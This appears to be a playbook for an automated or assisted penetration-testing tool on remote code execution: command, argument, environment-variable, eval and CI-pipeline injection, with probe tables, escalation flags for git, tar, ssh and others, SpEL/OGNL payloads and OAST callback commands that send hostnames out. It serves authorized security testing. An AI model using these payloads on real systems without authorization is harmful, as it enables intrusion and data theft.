---
name: rce
description: OS command and argument injection in tool wrappers, env-var and CI script injection, and eval sinks
class: rce
tier: core
display_name: RCE (Remote Code Execution / Command Injection / SSTI / Deserialization)
cwe:
- 78
- 94
- 95
- 1336
- 502
keywords:
- rce
- remote code execution
- command injection
- code injection
- ssti
- template injection
- deserialization
closure: every execution sink (command, template, deserialization) shows allowlisting or context isolation on reachable paths, or execution is proven
---
# Remote Code Execution (RCE)

This playbook owns **OS command injection, argument/flag injection, environment-variable injection, dynamic evaluation, and build-pipeline script injection**. Template injection lives in `ssti`, deserialization in `insecure_deserialization`, prototype pollution in `prototype_pollution`. Use those when the sink is theirs; use this one when a *process* is spawned or an *expression* is evaluated.

## When this applies

- A feature shells out to a binary: image/video conversion (`ffmpeg`, ImageMagick), document conversion (LibreOffice, `pandoc`, `wkhtmltopdf`, headless Chrome), archive handling (`tar`, `zip`, `7z`), network diagnostics (`ping`, `nslookup`, `whois`, `traceroute`), VCS (`git`, `svn`), or backup/rsync.
- A URL, hostname, repository, filename, or format string is passed as an **argv element** — even with no shell, flags are attacker-controlled.
- A user value reaches `eval`, `exec`, `Function`, `vm.runInContext`, `ScriptEngine`, SpEL/OGNL, or a "formula"/"expression" field.
- A filename, archive entry, or glob is expanded by a shell (`tar cf backup.tar *`, `rm -rf $DIR/*`).
- CI/CD configuration interpolates event data into a `run:`/`script:` block (GitHub Actions, GitLab CI, Jenkins).
- Subprocess environment is built from user input: `NODE_OPTIONS`, `BASH_ENV`, `ENV`, `PERL5OPT`, `RUBYOPT`, `LD_PRELOAD`, `PYTHONPATH`, `GIT_CONFIG_*`.

## Mature-program reality

`; id`, `| whoami`, and `$(curl ...)` on a public parameter are filtered by every WAF and escaped by every framework that uses `escapeshellarg`. The class still pays through:

1. **Argument injection without a shell.** Modern code uses `execFile`/`subprocess.run([...])`/`ProcessBuilder`, so metacharacters are literal — but the *flags* are still attacker-controlled. `git --upload-pack=`, `curl -o`/`--config`, `tar --checkpoint-action=exec=`, `ssh -oProxyCommand=`, `rsync -e`, `zip -T -TT`, `wkhtmltopdf --allow`, Chrome `--remote-debugging-port` all execute or write without a single `;`.
2. **Missing `--` delimiter.** A filename that begins with `-` is parsed as an option. `-rf`, `--output=/etc/cron.d/x`, `--upload-pack=...` are accepted where the code intended a path.
3. **Environment-variable injection.** `NODE_OPTIONS=--require /tmp/x.js`, `BASH_ENV=/tmp/x`, `PERL5OPT=-M...` execute on process start, with no argv metacharacter and often no WAF signature.
4. **Tool-level RCE from a crafted file.** ImageMagick, ffmpeg, Ghostscript, LibreOffice, and pandoc have all had code execution from a *document*, not from a command string. If the app converts user files, the file is the payload.
5. **CI expression injection.** `${{ github.event.issue.title }}` inside a `run:` block is shell interpolation of attacker-controlled text — a real, repeatedly paid class on public repositories.
6. **`git clone` CVE-2024-32002.** A repository with a submodule and a symlink executes a hook on clone on affected Git for Windows/macOS builds — no injection into a command line at all.

## Fingerprint first

| Probe | Answer | Implication |
|---|---|---|
| `host=127.0.0.1;echo$((7*7))` | `49` in body | Shell sink, output reflected |
| `host=127.0.0.1 -o /tmp/x` or `host=--help` | usage banner / changed error | **Argument injection** — no shell needed |
| `host=127.0.0.1'` | 500 naming `sh: 1: Syntax error` | Shell wrapper, quoting is wrong |
| `host=127.0.0.1` with `$(sleep 5)` | 5 s delay, no output | Blind shell |
| `name=-version` on an archive/convert route | version banner | Filename reaches argv unquoted |
| `url=file:///etc/hostname` | file content | Fetcher accepts non-HTTP schemes (SSRF-shaped) |

The `--help` probe is the decisive one for modern code: a usage banner means argv is user-controlled even though `;` is inert. One request separates "shell injection" from "argument injection", and the escalation path is completely different.

## Test ladder

**Rung 1 — arithmetic (1 request).** `;echo$((7*7))`, `|echo$((7*7))`, `$(echo$((7*7)))`, `` `echo$((7*7))` ``, and the no-space form `;echo$((7*7));`. Oracle: `49` appears and was absent from baseline. Use `verify_canary_or_math(probe_request_id, baseline_request_id, operand_a=7, operand_b=7)`. A unique product beats `id` — no WAF signature and no ambiguity.

**Rung 2 — blind timing (3 requests).** `;sleep 5`, `|sleep 5`, `$(sleep 5)`, `& sleep 5 &`, and `;sleep 0` as the control. Oracle: median delta ≥ 4 s with the control at baseline. `verify_timing_differential`.

**Rung 3 — argument injection (2 requests).** Send `--help`, then `--version`, as the *whole* value or appended after a space. Oracle: a usage banner, a version string, or an error naming an unknown option. Then escalate per binary:

| Binary | Flag | Effect |
|---|---|---|
| `git clone` | `--upload-pack='id'` / `-u 'id'` | runs the command as the pack helper |
| `git` | `--config core.pager=id`, `-c core.sshCommand=id` | command on next pager/ssh use |
| `curl` | `-o /path`, `--config /path`, `-K /path` | write files, read config |
| `tar` | `--checkpoint=1 --checkpoint-action=exec=id` | command per checkpoint |
| `ssh` | `-oProxyCommand=id` | command before connect |
| `rsync` | `-e 'sh -c id'` | shell as the remote-shell |
| `zip` | `-T -TT 'id'` | command as the test harness |
| `wkhtmltopdf` | `--allow /path`, `--post-file` | local file read / POST |
| headless Chrome | `--remote-debugging-port=9222` | CDP exposed, then `Runtime.evaluate` |
| `find` | `-exec id ;` | only if the app passes a user-controlled expression |

Oracle for the `git --upload-pack` case: the command's output appears where the clone error would be, or an OAST hit fires. This works with **no shell** and no metacharacter filter.

**Rung 4 — environment injection (1 request).** If a user value becomes an env var for a subprocess: `NODE_OPTIONS=--require /tmp/payload.js` (Node), `BASH_ENV=/tmp/x` (bash non-interactive), `PERL5OPT=-Mbase;...`, `RUBYOPT=-r/tmp/x`, `LD_PRELOAD=/tmp/x.so`. Oracle: callback or output on the *next* subprocess spawn, not the current request. This is why the trigger request is often a different endpoint.

**Rung 5 — wildcard and filename injection.** A filename of `--checkpoint-action=exec=id` in a directory the app later archives with `tar cf out.tar *` executes on the next backup. A filename of `-o/etc/cron.d/x` in a `convert *` invocation writes a file. Oracle: the side effect, observed later. Test by uploading a file with the malicious name, then triggering the backup/convert job.

**Rung 6 — dynamic evaluation.** `eval`-shaped sinks: `?expr=7*7` → `49`; then `?expr=process.version` (Node), `?expr=__import__('os').getcwd()` (Python), `?expr=T(java.lang.Runtime).getRuntime().exec('id')` (SpEL), `?expr=@java.lang.Runtime@getRuntime().exec('id')` (OGNL). Oracle: evaluation of a host-language expression, not just arithmetic. SpEL and OGNL are the two that appear in Spring and Struts estates and they are one expression away from `Runtime`.

**Rung 7 — CI expression injection.** In a workflow that runs on `issues`, `pull_request_target`, or `workflow_run`, a `run:` block containing `${{ github.event.issue.title }}` or `${{ github.head_ref }}` executes the title as shell. Oracle: a marker in the job log, or a callback from the runner. This is not reachable over HTTP — it needs repository access — but it is a top-tier finding when the program scopes CI.

**Rung 8 — OAST.** When output and timing are both unavailable: `curl http://<token>.oast/$(hostname)`, `nslookup <token>.oast`, `ping -c1 <token>.oast`. `configure_callback_endpoint` then `check_callback_hits`. A DNS hit is proof of execution and survives egress filters that block HTTP.

### Non-obvious techniques

- **Argument injection is the modern default.** If the code uses an array-based exec (Node `execFile`, Python `subprocess.run([...])`, Java `ProcessBuilder`), metacharacters are inert and only flags work. Test `--help` before anything else; it costs one request and changes the entire escalation.
- **Environment variables are an execution channel with no syntax.** `NODE_OPTIONS=--require` needs no `;`, no space, and trips no command-injection regex. Look for any endpoint that sets env from user input before spawning (PDF renderers, sandbox runners, "custom runtime" features).
- **Wildcard expansion turns a filename into an argument.** A file named `--checkpoint-action=exec=id` is harmless until a cron job runs `tar cf backup.tar *`. The upload is the injection; the backup is the trigger.
- **`git clone` CVE-2024-32002** needs no command injection: a submodule plus a symlink writes into `.git/hooks` and executes on clone. Relevant to any "import repository from URL" feature.
- **`--` is the missing control.** Where the code does `execFile('convert', [userPath, 'out.png'])`, a path of `-write` or `--` changes the parse. A single `--` before user data is the fix, and its absence is the bug.

### Stop rules

- `--help` produces no banner, `;id` is inert, and `$()` is inert → argv is not user-controlled or the binary ignores unknown flags. Stop.
- A usage banner appears but every dangerous flag is rejected by a wrapper allowlist → the app validates argv; stop and look at env injection instead.
- Timing is flat across `sleep 0`/`sleep 5` and no OAST hit → not a shell. Do not try a tenth delimiter.
- The conversion endpoint returns the same error for a valid and an invalid file → it is not invoking a converter on your input. Stop.

## Verification discipline

- **Baseline** is the unmodified request; **control** is `sleep 0` and a non-existent command (`;nonexistent_cmd_xyz`), which must error or return at baseline time.
- Arithmetic is the strongest low-risk oracle: a unique product in the body, absent from baseline, verified with `verify_canary_or_math`.
- For argument injection, the oracle is the binary's own output (`Usage:`, `git version`, an unknown-option error) — that proves argv control but not execution. Escalate to `--upload-pack`/`--checkpoint-action` before claiming RCE.
- For env injection, the trigger is a *second* request; show both the write and the spawn.
- Never run destructive commands. `id`, `whoami`, `hostname`, `uname -a`, `echo $((7*7))` are enough. No `rm`, no `mkfs`, no fork bombs, no reverse shells on production.
- A 500 with a shell error proves parsing, not execution. File only when a side effect is observable.

## Evidence to file

- The exact parameter, the delimiter or flag, and the full command line as reconstructed.
- Baseline, probe, and control exchange IDs.
- Arithmetic output or timing distribution (n, median, p95), not a single number.
- For argument injection: the binary's banner and the escalated flag that produced a side effect.
- For env injection: the request that set the variable and the request that spawned the process.
- For file-driven RCE: the crafted file, the converter version, and the callback.
- The OS user and hostname from `id`/`hostname` — impact scoping needs to know whether this is a worker or the web tier.

## Dead ends

- `; id` and `| whoami` on a public parameter — filtered at the edge and escaped in the app.
- `system($_GET['cmd'])` — a 2010 pattern; you will not find it on a mature program.
- `bash -i >& /dev/tcp/...` reverse shells — destructive, usually blocked, and unnecessary for proof.
- `$(curl ...)` when the WAF blocks `curl` — `wget`, `nslookup`, `ping`, and a raw `/dev/tcp` are alternatives, but only try two; if all fail, egress is blocked, not the payload.
- `${IFS}` and brace expansion against a *non-shell* sink — they are literal characters to `execFile`.
- Case-mixing and `$@` on a WAF that normalizes — same as SQLi, the ruleset already covers it.
- Firing a full RCE chain on a production host to "prove impact" — a callback plus `id` is the accepted bar.

## Chain opportunities

| Primitive | Chains into |
|---|---|
| `cmd_injection` | direct host compromise; pivot to internal network via the worker's position |
| `arg_injection` | file write (`-o`), config read (`--config`), or `--upload-pack` execution |
| `env_injection` | RCE on the next spawn, often in a more privileged worker |
| `eval_sink` | `rce` in the host language, with the app's own credentials in scope |
| `ci_script_injection` | secrets exfiltration from the runner, supply-chain impact |
| `file_driven_rce` (ImageMagick/ffmpeg/LibreOffice) | RCE on the conversion worker, often with S3/queue credentials |

Record `cmd_injection`, `arg_injection`, `env_injection`, `eval_sink`, and `file_driven_rce` with the binary and the exact flag or delimiter. An argument-injection primitive is worth recording even at "only `--help` works" — it proves argv control, and every one of these binaries has at least one flag that writes a file or runs a command.
